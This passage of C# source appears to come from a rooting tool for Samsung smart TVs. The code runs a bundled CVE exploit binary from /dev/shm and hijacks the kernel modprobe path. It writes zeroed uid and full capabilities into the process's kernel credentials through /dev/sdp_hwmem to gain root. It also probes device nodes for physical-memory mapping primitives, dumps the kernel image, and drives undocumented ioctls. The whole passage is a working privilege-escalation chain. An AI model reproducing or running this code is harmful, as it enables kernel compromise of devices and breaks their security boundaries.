            uint modPa = K.Phys(K.ModprobeVA, delta);
            bool modOk = false;
            try
            {
                byte[] mb = mem.ReadBytes(modPa, 20);
                modOk = Encoding.ASCII.GetString(mb, 0, 14) == "/sbin/modprobe";
            }
            catch { modOk = false; }
            string pre = ReadSysctlModprobe();
            sc.Append("modPa=0x").Append(modPa.ToString("x8")).Append(" mod=").Append(modOk ? "ok" : "bad").Append(" pre=").Append(pre);
            if (!modOk) return sc.ToString();
            CrashBreadcrumb("pre-cve modPa=0x" + modPa.ToString("x8"));
            string dir = "";
            try { dir = Path.GetDirectoryName(typeof(Payload).Assembly.Location); } catch { }
            if (string.IsNullOrEmpty(dir)) dir = "/opt/usr/apps/org.vetro.physmap/bin";
            string srcElf = Path.Combine(dir, "vetro-cve.elf");
            byte[] elf = null;
            try { elf = File.ReadAllBytes(srcElf); } catch { }
            if (elf == null || elf.Length < 1000)
            {
                sc.Append(" elf=missing");
                Say("CVE elf missing at " + srcElf);
                return sc.ToString();
            }
            int stale = KillStaleExploitProcs();
            int qclean = CleanupOwnMsgQueues();
            if (stale > 0 || qclean > 0) Say("CVE cleanup procs=" + stale + " msgq=" + qclean);
            string work = "/dev/shm/xrun";
            string post = pre;
            int sysrc = -1; bool hwOpen = false; int lastErr = 0; int usedTry = 0;
            for (int attempt = 1; attempt <= 3; attempt++)
            {
                if (attempt > 1)
                {
                    KillStaleExploitProcs();
                    CleanupOwnMsgQueues();
                    Thread.Sleep(400);
                }
                string wd = NewWorkDir(attempt);
                try { Directory.CreateDirectory(wd); } catch { }
                byte[] patched = PatchExploitWorkDir(elf, wd);
                if (patched == null) { sc.Append(" pathpatch=FAIL"); break; }
                string expPath = wd + "/full_exploit";
                try { File.WriteAllBytes(expPath, patched); Native.chmod(expPath, 493); }
                catch (Exception ex) { sc.Append(" write=ERR:" + ex.GetType().Name); return sc.ToString(); }
                work = wd; WorkDir = wd; usedTry = attempt;
                Say("CVE run attempt=" + attempt + " bytes=" + patched.Length + " at " + expPath + " pre=" + pre);
                sysrc = RunExploitDirect(expPath, wd, wd + "/out.txt");
                Say("CVE direct attempt=" + attempt + " rc=" + sysrc);
                hwOpen = false; lastErr = 0;
                for (int i = 0; i < 20 && !hwOpen; i++)
                {
                    int tfd = Native.open("/dev/sdp_hwmem", 2 | 0x800);
                    if (tfd >= 0) { hwOpen = true; Native.close(tfd); break; }
                    lastErr = Native.Errno();
                    Thread.Sleep(200);
                }
                post = ReadSysctlModprobe();
                Say("CVE attempt=" + attempt + " post=" + post + " hw=" + (hwOpen ? "ok" : ("e" + lastErr)));
                if (hwOpen || post == "/dev/shm/x") break;
            }
            sc.Append(" try=").Append(usedTry).Append(" post=").Append(post).Append(" hw=").Append(hwOpen ? "ok" : ("e" + lastErr));
            string dOut = CveOut(work + "/out.txt", 100);
            string dA = CveBrief(work + "/RESULT_fulla", 280);
            string dB = CveBrief(work + "/RESULT_fullb", 260);
            string dK = CvePick(work + "/RESULT_fullb", new[] { "FUSE_MOUNT", "FUSE_FILE_OPEN", "FUSE_MMAP", "GOAL_ADDR", "GOAL=", "MSGSND_RC", "MODPROBE_SYSCTL=" }, 150);
            sc.Append(" sys=").Append(sysrc).Append(" ").Append(dOut).Append(" a=").Append(dA).Append(" b=").Append(dB).Append(" k=").Append(dK);
            Say("CVE diag sys=" + sysrc + " " + dOut + " a=" + dA + " b=" + dB + " k=" + dK);
            if (hwOpen)
            {
                string w1 = SdpHwmemWrite(credPhys + K.CRED_UID_OFF, new byte[K.CRED_UID_LEN]);
                string w2 = SdpHwmemWrite(credPhys + K.CRED_CAPS_OFF, caps);
                byte[] orig = new byte[64];
                byte[] os = Encoding.ASCII.GetBytes("/sbin/modprobe");
                Buffer.BlockCopy(os, 0, orig, 0, os.Length);
                string w3 = SdpHwmemWrite(modPa, orig);
                mem.FlushMap();
                uint aUid = mem.Read32(credPhys + 4), aGid = mem.Read32(credPhys + 8), aEuid = mem.Read32(credPhys + 0x14), aEgid = mem.Read32(credPhys + 0x18);
                uint nUid = Native.getuid(), nEuid = Native.geteuid(), nGid = Native.getgid(), nEgid = Native.getegid();
                Say("CVE hw write=" + w1 + "/" + w2 + "/restore=" + w3 + " rb=" + aUid + "/" + aGid + "/" + aEuid + "/" + aEgid + " id=" + nUid + "/" + nEuid + "/" + nGid + "/" + nEgid);
                sc.Append(" H=").Append(w1.StartsWith("ok") && w2.StartsWith("ok") ? "ok" : (w1 + "/" + w2)).Append(" rb=").Append(aUid).Append("/").Append(aGid).Append("/").Append(aEuid).Append("/").Append(aEgid).Append(" id=").Append(nUid).Append("/").Append(nEuid).Append("/").Append(nGid).Append("/").Append(nEgid);
                if (aUid == 0u && aGid == 0u && aEuid == 0u && aEgid == 0u && nUid == 0u && nEuid == 0u && nGid == 0u && nEgid == 0u) rootNow = true;
            }
            try
            {
                foreach (string f in new[] { "RESULT_fulla", "RESULT_fullb", "FAT_OK_fulla", "FAT_OK_fullb", "out.txt" })
                {
                    string p = work + "/" + f;
                    if (File.Exists(p))
                    {
                        string t = File.ReadAllText(p).Replace("\r", " ").Replace("\n", " ").Trim();
                        if (t.Length > 400) t = t.Substring(0, 400);
                        Say("CVE file " + f + ": " + t);
                    }
                }
            }
            catch { }
            try
            {
                string m = File.ReadAllText("/dev/shm/vetro-modprobe-ran.txt").Replace("\r", " ").Replace("\n", " ").Trim();
                if (m.Length > 120) m = m.Substring(0, 120);
                Say("CVE modprobe-ran: " + m);
                sc.Append(" ran=1");
            }
            catch { }
            return sc.ToString();
        }
        private static string ReadSelfComm() { try { return File.ReadAllText("/proc/self/comm").Trim(); } catch { return ""; } }
        private static string ReadSmall(string path, int max)
        {
            try
            {
                if (!File.Exists(path))
                {
                    int fd = Native.open(path, 0);
                    if (fd < 0)
                    {
                        int en = Native.Errno();
                        return "none(" + (en == 13 ? "EACCES" : (en == 2 ? "ENOENT" : ("E" + en))) + ")";
                    }
                    Native.close(fd);
                }
                string t = File.ReadAllText(path).Trim().Replace("\r", "").Replace("\n", " ");
                if (t.Length == 0) return "empty";
                return t.Length > max ? t.Substring(0, max) + "..." : t;
            }
            catch (Exception e) { return "err:" + e.GetType().Name; }
        }

        private static string NetDiag()
        {
            var sb = new StringBuilder();
            string lbl = "";
            try { lbl = File.ReadAllText("/proc/self/attr/current").TrimEnd('\0', '\n', '\r'); } catch { }
            string cap = "";
            try { foreach (string l in File.ReadAllLines("/proc/self/status")) if (l.StartsWith("CapEff:")) cap = l.Substring(7).Trim(); } catch { }
            sb.Append("lbl=" + lbl + " cap=" + cap);
            int port = 26202;
            try
            {
                string cfg = File.ReadAllText(Agent.CFG);
                Match mp = Regex.Match(cfg, "\"port\"\\s*:\\s*(\\d+)");
                if (mp.Success) port = int.Parse(mp.Groups[1].Value);
            }
            catch { }
            sb.Append(" p=" + port);
            try
            {
                var ln = new TcpListener(IPAddress.Loopback, 0);
                ln.Start();
                int lp = ((IPEndPoint)ln.LocalEndpoint).Port;
                bool okc = false; string es = "";
                try
                {
                    using (var c = new TcpClient())
                    {
                        IAsyncResult ar = c.BeginConnect("127.0.0.1", lp, null, null);
                        if (ar.AsyncWaitHandle.WaitOne(2000)) { c.EndConnect(ar); okc = true; }
                        else { es = "timeout"; c.Close(); }
                    }
                }
                catch (Exception ex) { es = ex.GetType().Name + ":" + ex.Message; }
                ln.Stop();
                sb.Append(" slf=" + (okc ? "ok" : es));
            }
            catch (Exception ex) { sb.Append(" slf=ERR:" + ex.GetType().Name); }
            bool daemonConnected = false;
            try
            {
                daemonConnected = Persist.LiveRootDaemon();
            }
            catch { }
            if (daemonConnected)
            {
                sb.Append(" cs=skip-connected sh=skip");
                return "NET " + sb.ToString();
            }
            try
            {
                sb.Append(" cs4=" + TryTcp(AddressFamily.InterNetwork, "127.0.0.1", port));
                sb.Append(" cs6=" + TryTcp(AddressFamily.InterNetworkV6, "::ffff:127.0.0.1", port));
                sb.Append(" csd=" + TryTcpDefault(port));
            }
            catch (Exception ex) { sb.Append(" cs=ERR:" + ex.GetType().Name); }
            try
            {
                string outp = "/tmp/vpp-net.out";
                string sh = "#!/bin/bash\n{ exec 3<>/dev/tcp/127.0.0.1/" + port + "; } 2>/tmp/vpp-net.err && echo OK > " + outp + " || cp /tmp/vpp-net.err " + outp + "\n";
                File.WriteAllText("/tmp/vpp-net.sh", sh, new UTF8Encoding(false));
                try { File.Delete(outp); } catch { }
                Native.system("/bin/bash /tmp/vpp-net.sh >/dev/null 2>&1");
                string b = "";
                try { b = File.ReadAllText(outp).Trim(); } catch { }
                b = b.Replace("\r", " ").Replace("\n", " ").Replace("|", "/");
                if (b.Length > 70) b = b.Substring(0, 70);
                sb.Append(" sh=" + (b.Length == 0 ? "none" : b));
            }
            catch (Exception ex) { sb.Append(" sh=ERR:" + ex.GetType().Name); }
            return "NET " + sb.ToString();
        }

        private static string TryTcp(AddressFamily fam, string host, int port)
        {
            try
            {
                using (var c = new TcpClient(fam))
                {
                    IAsyncResult ar = c.BeginConnect(host, port, null, null);
                    if (ar.AsyncWaitHandle.WaitOne(2000)) { c.EndConnect(ar); return "ok"; }
                    c.Close(); return "timeout";
                }
            }
            catch (SocketException se) { return "se:" + se.SocketErrorCode; }
            catch (Exception ex) { return "ex:" + ex.GetType().Name; }
        }

        private static string TryTcpDefault(int port)
        {
            try
            {
                using (var c = new TcpClient())
                {
                    IAsyncResult ar = c.BeginConnect("127.0.0.1", port, null, null);
                    if (ar.AsyncWaitHandle.WaitOne(2000)) { c.EndConnect(ar); return "ok"; }
                    c.Close(); return "timeout";
                }
            }
            catch (SocketException se) { return "se:" + se.SocketErrorCode; }
            catch (Exception ex) { return "ex:" + ex.GetType().Name; }
        }


        private static void ShellProbe(string scriptPath, string outputPath)
        {
            Native.system("/bin/sh " + scriptPath + " > " + outputPath + " 2>&1");
        }

        internal static string ReadPrdInfoValue(string key)
        {
            foreach (string path in new[] { "/etc/prd_info.ini", "/etc/version.info" })
            {
                try
                {
                    foreach (string raw in File.ReadAllLines(path))
                    {
                        string line = raw.Trim();
                        if (!line.StartsWith(key + "=")) continue;
                        string v = line.Substring(key.Length + 1).Trim().TrimEnd(';').Trim();
                        if (v.Length > 0) return v;
                    }
                }
                catch { }
            }
            return "";
        }

        // Model first; RealModel is the only one some sets carry.
        internal static string PrdModel()
        {
            string m = ReadPrdInfoValue("Model");
            if (m.Length == 0) m = ReadPrdInfoValue("RealModel");
            return m;
        }

        private static string ReadFirmwareDetails()
        {
            string ver = ReadPrdInfoValue("Version");
            if (ver.Length == 0) return "FW=?";
            string build = ReadPrdInfoValue("Build");
            string date = ReadPrdInfoValue("Date");
            string time = ReadPrdInfoValue("Time");
            string s = "FW=" + ver;
            if (build.Length > 0) s += " BUILD=" + build;
            if (date.Length > 0) s += " DATE=" + date + (time.Length > 0 ? " " + time : "");
            return s;
        }

        private static bool FirmwareSupported(string ver)
        {
            if (Regex.IsMatch(ver, @"^T-(?:KSU2E[A-Z0-9]*|PTM[A-Z0-9]*|X22UD[A-Z0-9]*|NKL[A-Z0-9]*)-1722\.", RegexOptions.IgnoreCase)) return true;
            if (Regex.IsMatch(ver, @"^T-(?:PTMLWWC|PTMWWC|NKL[A-Z0-9]*)-1740\.", RegexOptions.IgnoreCase)) return true;
            if (Regex.IsMatch(ver, @"^T-NKL[A-Z0-9]*-0090(?:[.-]|$)", RegexOptions.IgnoreCase)) return true;
            return false;
        }

        private static string ReadKernelVersion()
        {
            try
            {
                string k = File.ReadAllText("/proc/version").Trim();
                if (k.Length > 0) return k;
            }
            catch { }
            return "?";
        }

        private static List<string> ListAlsaNodes()
        {
            var list = new List<string>();
            try { list.AddRange(Directory.GetFiles("/dev/snd", "compr*")); } catch { }
            if (list.Count == 0)
            {
                for (int i = 0; i < 16; i++) list.Add("/dev/snd/comprC0D" + i);
            }
            list.Sort();
            return list;
        }

        private static List<long> AlsaMapAddrs()
        {
            var list = new List<long>();
            list.Add(0x6C300000L);
            foreach (string root in new[] { "/proc/device-tree", "/sys/firmware/devicetree/base" })
            {
                try
                {
                    string f = Path.Combine(root, "sdp_mmap", "samsung,ae0");
                    if (!File.Exists(f)) { f = Path.Combine(root, "sdp_mmap", "samsung,ae0"); }
                    if (!File.Exists(f)) continue;
                    byte[] b = File.ReadAllBytes(f);
                    if (b.Length >= 12)
                    {
                        ulong a = ((ulong)b[0] << 24) | ((ulong)b[1] << 16) | ((ulong)b[2] << 8) | b[3];
                        a = (a << 32) | ((ulong)b[4] << 24) | ((ulong)b[5] << 16) | ((ulong)b[6] << 8) | b[7];
                        long x = (long)(a + 0x2300000UL);
                        if (!list.Contains(x)) list.Add(x);
                        if (!list.Contains(x + 0x100000L)) list.Add(x + 0x100000L);
                    }
                    break;
                }
                catch { }
            }
            return list;
        }

        // Every way this kernel might let us at a page, in the order that keeps what already works on other
        // TVs first: the fixed-address private mapping (the primitive the 1722.0/1722.1 sets accept), the
        // same address shared, kernel-chosen addresses, the reopen-per-page variants (for a driver that
        // allows one mapping per open file), then read-only for a unit that will not give a write primitive.
        private static List<MapStrategy> AlsaStrategies(string path)
        {
            var l = new List<MapStrategy>();
            foreach (long ma in AlsaMapAddrs())
            {
                l.Add(new MapStrategy("fix-priv", ma, 3, 0x10 | 2, false, null));
                l.Add(new MapStrategy("fix-shared", ma, 3, 0x10 | 1, false, null));
            }
            l.Add(new MapStrategy("anon-shared", 0, 3, 1, false, null));
            l.Add(new MapStrategy("anon-priv", 0, 3, 2, false, null));
            l.Add(new MapStrategy("reopen-fix-priv", 0x6C300000, 3, 0x10 | 2, true, path));
            l.Add(new MapStrategy("reopen-anon-shared", 0, 3, 1, true, path));
            l.Add(new MapStrategy("ro-fix-shared", 0x6C300000, 1, 0x10 | 1, false, null));
            l.Add(new MapStrategy("ro-anon-shared", 0, 1, 1, false, null));
            return l;
        }

        // One page, one strategy. 0 on success, else errno. A reopen strategy opens the node for this page
        // only, which is what a driver that allows a single mapping per open file needs.
        private static int MapPage(int fd, MapStrategy st, uint page, byte[] into)
        {
            int useFd = fd;
            if (st.Reopen && st.Path != null)
            {
                useFd = Native.open(st.Path, 0x800 | O_CLOEXEC);
                if (useFd < 0) return Native.Errno();
            }
            IntPtr addr = st.Fixed == 0 ? IntPtr.Zero : new IntPtr(st.Fixed);
            IntPtr p = Native.mmap64(addr, (UIntPtr)0x1000, st.Prot, st.Flags, useFd, (long)page);
            int err = 0;
            if (p == new IntPtr(-1) || p == IntPtr.Zero) err = Native.Errno();
            else
            {
                if (into != null) { try { Marshal.Copy(p, into, 0, into.Length); } catch { } }
                Native.munmap(p, (UIntPtr)0x1000);
            }
            if (st.Reopen && useFd >= 0) { try { Native.close(useFd); } catch { } }
            return err;
        }

        // A node is usable only if it serves TWO different pages. The image page only tells us which kernel
        // this is; the walk needs a second page, and NKLS-1722.1 (UN50AU8000FXZA, 2026-12-21) answered the
        // image at 0x40008000 and EINVAL for the next one, aborting the whole run. So the second page is
        // tested here, every strategy is tried, and what fails is reported instead of guessed at.
        internal static string AlsaDiag = "";
        internal static string SdpDiag = "";
        private static K.Variant SdpSingle = null;
        private static int SdpSingleFd = -1;
        private static uint SdpSingleBase = 0;

        private static bool FindAlsa(List<MemRange> ranges, bool haveMem, List<uint> cands, out string node, out int fd, out uint basePhys, out K.Variant variant, out MapStrategy mode)
        {
            node = ""; fd = -1; basePhys = 0; variant = null; mode = null;
            var paths = ListAlsaNodes();
            string singleNode = ""; uint singleBase = 0; K.Variant singleVar = null; int singleFd = -1; MapStrategy singleMode = null;
            var diag = new List<string>();
            foreach (string pth in paths)
            {
                int f = Native.open(pth, 0x800 | O_CLOEXEC);
                if (f < 0) continue;
                bool mappedAny = false, keepFd = false;
                foreach (MapStrategy st in AlsaStrategies(pth))
                {
                    foreach (uint c in cands)
                    {
                        if (!InsideRam(ranges, haveMem, c, 0x1000)) continue;
                        byte[] pg = new byte[16];
                        int e = MapPage(f, st, c, pg);
                        if (e != 0) continue;
                        mappedAny = true;
                        var sv = SigVariant(pg);
                        if (sv == null)
                        {
                            if (diag.Count < 24 && c == 0x40008000u && st.Name == "fix-priv")
                                diag.Add(Path.GetFileName(pth) + ":sig=" + BitConverter.ToUInt32(pg, 0).ToString("x8") + "," + BitConverter.ToUInt32(pg, 4).ToString("x8"));
                            if (ProbeHint.Length < 700 && c == 0x40008000u && st.Name == "fix-priv")
                                ProbeHint += "alsa:" + Path.GetFileName(pth) + ":0x" + c.ToString("x8") + "=" + BitConverter.ToUInt32(pg, 0).ToString("x8") + "," + BitConverter.ToUInt32(pg, 4).ToString("x8") + ";";
                            continue;
                        }
                        // The walk's next page is not the neighbour of the image: it reads base + 0x16000 and
                        // then init_task. Testing the neighbour proved little and, on the way down, left
                        // InsideRam: c - 0x1000 could sit outside declared RAM.
                        uint second = WalkSecondPage(c);
                        if (!InsideRam(ranges, haveMem, second, 0x1000)) second = c + 0x1000u;
                        int e2 = MapPage(f, st, second, null);
                        if (e2 != 0 && second != c + 0x1000u) e2 = MapPage(f, st, c + 0x1000u, null);
                        if (e2 == 0)
                        {
                            node = pth; fd = f; basePhys = c; variant = sv; mode = st;
                            if (singleFd >= 0 && singleFd != f) { try { Native.close(singleFd); } catch { } singleFd = -1; }
                            AlsaDiag = Path.GetFileName(pth) + ":" + st.Name + " base=0x" + c.ToString("x8") + " 2nd=ok";
                            return true;
                        }
                        if (diag.Count < 24) diag.Add(Path.GetFileName(pth) + ":" + st.Name + ":2nd=E" + e2);
                        if (singleVar == null)
                        {
                            singleNode = pth; singleBase = c; singleVar = sv; singleFd = f; singleMode = st;
                            keepFd = true;
                        }
                        break; // this strategy answers for the image page; further candidates cannot differ
                    }
                }
                if (!mappedAny && diag.Count < 24) diag.Add(Path.GetFileName(pth) + ":no-map");
                if (!keepFd) Native.close(f);
            }
            if (singleVar != null)
            {
                // Nothing serves a second page. Keep the single-page hit so the report still names the kernel,
                // but say so: every read past the image page will fail.
                node = singleNode; fd = singleFd; basePhys = singleBase; variant = singleVar; mode = singleMode;
                AlsaDiag = string.Join(";", diag.ToArray()) + " -> one page only (" + singleMode.Name + ")";
                return true;
            }
            AlsaDiag = string.Join(";", diag.ToArray());
            return false;
        }

        private static bool FindSdpMem(List<MemRange> ranges, bool haveMem, List<uint> cands, out string node, out int fd, out uint basePhys, out K.Variant variant, out MapStrategy mode)
        {
            node = "/dev/sdp_mem"; fd = -1; basePhys = 0; variant = null;
            mode = new MapStrategy("sdp-fix-shared", 0x6C300000, PROT_RW, 0x11, false, null);
            try
            {
                if (!File.Exists(node)) return false;
                int f = Native.open(node, O_RDWR | O_NONBLOCK | O_CLOEXEC);
                if (f < 0) return false;
                foreach (uint c in cands)
                {
                    if (!InsideRam(ranges, haveMem, c, 0x1000)) continue;
                    uint pg = c & 0xfffff000u;
                    IntPtr p = Native.mmap64(new IntPtr(0x6C300000), (UIntPtr)0x1000, PROT_RW, 0x11, f, (long)pg);
                    if (p == new IntPtr(-1) || p == IntPtr.Zero) continue;
                    byte[] page = new byte[16];
                    try { Marshal.Copy(p, page, 0, 16); } catch { page = new byte[16]; }
                    Native.munmap(p, (UIntPtr)0x1000);
                    var sv = SigVariant(page);
                    if (sv != null)
                    {
                        // same rule as the ALSA nodes, and the same page: base + 0x16000 is what the walk
                        // reads next, not the neighbour of the image
                        uint second = WalkSecondPage(pg);
                        if (!InsideRam(ranges, haveMem, second, 0x1000)) second = pg + 0x1000u;
                        int e2 = MapPage(f, mode, second, null);
                        if (e2 != 0 && second != pg + 0x1000u) e2 = MapPage(f, mode, pg + 0x1000u, null);
                        if (e2 == 0)
                        {
                            fd = f; basePhys = pg; variant = sv;
                            SdpDiag = "sdp_mem:" + mode.Name + " base=0x" + pg.ToString("x8") + " 2nd=ok";
                            return true;
                        }
                        if (SdpSingle == null) { SdpSingle = sv; SdpSingleFd = f; SdpSingleBase = pg; }
                        SdpDiag = "sdp_mem:" + mode.Name + ":2nd=E" + e2;
                        continue;
                    }
                }
                if (SdpSingle != null && SdpSingleFd == f)
                {
                    // r105 accepted this node on the image page alone; dropping it here would turn a rule
                    // about the walk into a TV that stopped working. Keep it, and say what it is.
                    fd = f; basePhys = SdpSingleBase; variant = SdpSingle;
                    SdpDiag += " -> one page only (" + mode.Name + ")";
                    return true;
                }
                Native.close(f);
            }
            catch { if (SdpSingle != null && SdpSingleFd >= 0) { try { Native.close(SdpSingleFd); } catch { } SdpSingleFd = -1; } }
            return false;
        }

        private static string VideoName(string nn)
        {
            try
            {
                string p = "/sys/class/video4linux/" + nn + "/name";
                if (File.Exists(p))
                {
                    string n = File.ReadAllText(p).Trim().Replace(' ', '_').Replace(',', ';');
                    if (n.Length > 40) n = n.Substring(0, 40);
                    return n;
                }
            }
            catch { }
            return "?";
        }
        private static string[] ExtraNodes()
        {
            var list = new List<string>();
            foreach (string p in new[] { "/dev/dvb/adapter0/dvr0", "/dev/dvb/adapter0/demux0", "/dev/fb0", "/dev/fb1", "/dev/dri/card0", "/dev/ion", "/dev/dma_heap/system", "/dev/media0", "/dev/v4l-subdev0", "/dev/sdp_mem", "/dev/sdp_hwmem" })
                if (File.Exists(p)) list.Add(p);
            return list.ToArray();
        }

        // The static probe answers questions about this TV from the app's own context: whether a host can be
        // exec'd from /dev/shm, and what /dev/sdp_mem does in the fixed-map shape PTML-1740.0 proved. Every aux
        // probe sits on the failure path, so a TV that roots fine never asks - and neither did the boot-hook
        // path, which is most of the fleet that is already rooted: the previous build asked for it and it never
        // ran on a QE65S95BATXXC whose root comes from the hook. Once per boot, wherever the app lands.
        private static void PhysProbeOnce(List<string> S)
        {
            if (File.Exists("/tmp/.vetro-physprobe.once")) return;
            try
            {
                File.WriteAllText("/tmp/.vetro-physprobe.once", "1");
                string pr = RunPhysProbe();
                Say("PHYSPROBE=" + pr);
                S.Add("PHYSPROBE " + pr);
            }
            catch (Exception ex) { Say("PHYSPROBE=ERR " + ex.GetType().Name); S.Add("PHYSPROBE=ERR " + ex.GetType().Name); }
        }

        // 16 MB of the Image, read-only, written where the file server already looks. A TV whose walk fails still
        // maps the kernel fine - that is the whole point of the codec route - so the dump is what lets the next
        // variant be derived from the Image the TV actually runs instead of borrowed from a sibling firmware.
        // Nothing is written to the device's own partitions and the file is one more report artifact.
        private static void DumpKernelBestEffort(PhysMem mem, uint basePhys)
        {
            const int len = 16 * 1024 * 1024;
            try
            {
                var buf = new byte[len];
                for (int off = 0; off < len; off += 0x1000)
                {
                    byte[] page = mem.ReadBytes(basePhys + (uint)off, 0x1000);
                    Buffer.BlockCopy(page, 0, buf, off, 0x1000);
                }
                File.WriteAllBytes("/tmp/vetro-kernel-16m.bin", buf);
                string sha;
                using (var sha256 = System.Security.Cryptography.SHA256.Create())
                    sha = BitConverter.ToString(sha256.ComputeHash(buf)).Replace("-", "").ToLowerInvariant();
                Say("kimg=0x" + basePhys.ToString("x8") + " bytes=" + len + " sha256=" + sha);
            }
            catch (Exception ex) { Say("kimg=ERR " + ex.GetType().Name); }
        }

        private static string RunPhysProbe()
        {
            string outPath = "/tmp/vetro-physprobe.txt";
            try { File.Delete(outPath); } catch { }
            string dir = "";
            try { dir = Path.GetDirectoryName(typeof(Payload).Assembly.Location); } catch { }
            if (string.IsNullOrEmpty(dir) || !File.Exists(Path.Combine(dir, "vetro-physprobe.elf"))) dir = "/opt/usr/apps/org.vetro.physmap/bin";
            string src = Path.Combine(dir, "vetro-physprobe.elf");
            if (!File.Exists(src)) return "missing";
            string dst = "/dev/shm/vetro-physprobe.elf";
            try { File.Copy(src, dst, true); Native.chmod(dst, 493); } catch (Exception ex) { return "copy=" + ex.GetType().Name; }
            try
            {
                var psi = new ProcessStartInfo();
                psi.FileName = dst;
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                using (var p = Process.Start(psi))
                {
                    if (p == null) return "spawn=fail";
                    bool exited = p.WaitForExit(15000);
                    if (!exited) { try { p.Kill(); } catch { } return "timeout"; }
                }
            }
            catch (Exception ex) { return "exec=" + ex.GetType().Name; }
            string txt = "";
            try { txt = File.ReadAllText(outPath); } catch { }
            if (txt.Length == 0) return "no-output";
            txt = txt.Replace("\r", " ").Replace("\n", ";").Trim();
            if (txt.Length > 3500) txt = txt.Substring(0, 3500) + "...";
            return txt;
        }

        private static void AuxProbes(List<string> S)
        {
            try { string sdp = SdpProbe(); S.Add("SDP=" + sdp); Say(sdp); } catch (Exception ex) { S.Add("SDP=ERR " + ex.GetType().Name); Say("SDP=ERR " + ex.GetType().Name); }
            try { string ndp = NodeProbe(); S.Add("NODEP=" + ndp); Say("NODEP=" + ndp); } catch (Exception ex) { S.Add("NODEP=ERR " + ex.GetType().Name); Say("NODEP=ERR " + ex.GetType().Name); }
            try { string ppr = RunPhysProbe(); S.Add("PHYSPROBE=" + ppr); Say("PHYSPROBE=" + ppr); } catch (Exception ex) { S.Add("PHYSPROBE=ERR " + ex.GetType().Name); Say("PHYSPROBE=ERR " + ex.GetType().Name); }
        }

        // Read-only physical readability map. A page whose sampled bytes read back all zeros is
        // treated as not reachable through the physmap window, which separates a wrong VA->PA
        // guess (sdp_sparsemem) from a physmap mapping limit. Sampling three spots inside the
        // page because a leading-zero struct or free page also reads zero. No writes.
        private static int NonZeroBytes(PhysMem mem, uint phys, int len)
        {
            byte[] b = mem.ReadBytes(phys, len);
            int nz = 0;
            for (int i = 0; i < b.Length; i++) if (b[i] != 0) nz++;
            return nz;
        }
        private static string PaMap(PhysMem mem, uint from, uint to, uint step)
        {
            if (step == 0u || to < from) return "badrange";
            var sb = new StringBuilder();
            int n = (int)((to - from) / step) + 1;
            for (int i = 0; i < n; i++)
            {
                uint pa = from + (uint)i * step;
                string v;
                try
                {
                    int nz = NonZeroBytes(mem, pa, 64);
                    nz = Math.Max(nz, NonZeroBytes(mem, pa + 0x800u, 16));
                    nz = Math.Max(nz, NonZeroBytes(mem, pa + 0xfe0u, 16));
                    v = nz.ToString("x2");
                }
                catch { v = "E"; }
                if (sb.Length > 0) sb.Append(',');
                sb.Append(pa.ToString("x8")).Append('=').Append(v);
            }
            return sb.ToString();
        }
        private static void SayPaMap(PhysMem mem)
        {
            Say("PAMAP=" + PaMap(mem, 0x20000000u, 0x9c000000u, 0x04000000u));
            Say("PAEDGE=" + PaMap(mem, 0x3e000000u, 0x42000000u, 0x00200000u));
        }

        private static string NodeProbe()
        {
            var sb = new StringBuilder();
            string[] nodes = { "/dev/socite", "/dev/tzdev", "/dev/tzutl", "/dev/tzmem", "/dev/dri/card0", "/dev/mali0", "/dev/tztv_frc", "/dev/tztv_tcon", "/dev/tztv_frc_ew", "/dev/sdpfrc", "/dev/sdp_hwmem", "/dev/sdp_mem", "/dev/log_main", "/dev/lwipc", "/dev/smart_deadlock" };
            string label = "";
            try { label = File.ReadAllText("/proc/self/attr/current").Trim(); } catch { }
            sb.Append("label=").Append(label.Replace("|", "/").Replace(" ", "_")).Append(";");
            foreach (string path in nodes)
            {
                int fd = Native.open(path, 2 | 0x800);
                if (fd < 0) { sb.Append(Path.GetFileName(path)).Append("=e").Append(Native.Errno()).Append(";"); continue; }
                string extra = "";
                if (path == "/dev/socite")
                {
                    IntPtr buf = Marshal.AllocHGlobal(51201);
                    try
                    {
                        for (int i = 0; i < 51201; i++) Marshal.WriteByte(buf, i, 0);
                        int rc = Native.ioctl(fd, unchecked((int)0xC0044F09), buf);
                        int err = Native.Errno();
                        string txt = Marshal.PtrToStringAnsi(buf) ?? "";
                        if (rc == 0)
                        {
                            int len = txt.Length;
                            if (txt.Length > 320) txt = txt.Substring(0, 320);
                            extra = " list=rc0:len" + len + ":" + txt.Replace("|", "/").Replace("\n", " ").Replace("\r", " ");
                        }
                        else extra = " list=rc" + rc + ":e" + err;
                    }
                    catch (Exception ex) { extra = " list=ERR:" + ex.GetType().Name; }
                    finally { Marshal.FreeHGlobal(buf); }
                }
                else if (path == "/dev/tztv_frc")
                {
                    int rc0 = Native.ioctl(fd, 0, IntPtr.Zero);
                    extra = " i0=" + (rc0 < 0 ? ("-1/e" + Native.Errno()) : "0");
                    foreach (uint cmd in new uint[] { 0xC004663Eu, 0xC004665Bu, 0xC0046667u, 0xC004666Au })
                    {
                        IntPtr b = Marshal.AllocHGlobal(4);
                        try
                        {
                            Marshal.WriteInt32(b, 0);
                            int rc = Native.ioctl(fd, unchecked((int)cmd), b);
                            extra += " c" + cmd.ToString("x8") + "=" + (rc < 0 ? ("-1/e" + Native.Errno()) : ("0/x" + ((uint)Marshal.ReadInt32(b)).ToString("x8")));
                        }
                        finally { Marshal.FreeHGlobal(b); }
                    }
                }
                else if (path == "/dev/tzmem")
                {
                    int rc0 = Native.ioctl(fd, 0, IntPtr.Zero);
                    extra = " i0=" + (rc0 < 0 ? ("-1/e" + Native.Errno()) : "0");
                    IntPtr mp = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, 1, 1, fd, 0);
                    if (mp == new IntPtr(-1) || mp == IntPtr.Zero)
                    {
                        extra += " mm=e" + Native.Errno();
                    }
                    else
                    {
                        byte[] pg = new byte[16];
                        try { Marshal.Copy(mp, pg, 0, 16); } catch { }
                        Native.munmap(mp, (UIntPtr)0x1000);
                        string w = ""; for (int i = 0; i < 16; i += 4) w += BitConverter.ToUInt32(pg, i).ToString("x8") + " ";
                        extra += " mm=ok:" + w.Trim();
                    }
                }
                else
                {
                    int rc = Native.ioctl(fd, 0, IntPtr.Zero);
                    extra = " i0=" + (rc < 0 ? ("-1/e" + Native.Errno()) : "0");
                }
                sb.Append(Path.GetFileName(path)).Append("=ok").Append(extra).Append(";");
                Native.close(fd);
            }
            string dt = "proc_sdp_mmap=" + NodePathState("/proc/device-tree/sdp_mmap")
                + ",sys_sdp_mmap=" + NodePathState("/sys/firmware/devicetree/base/sdp_mmap")
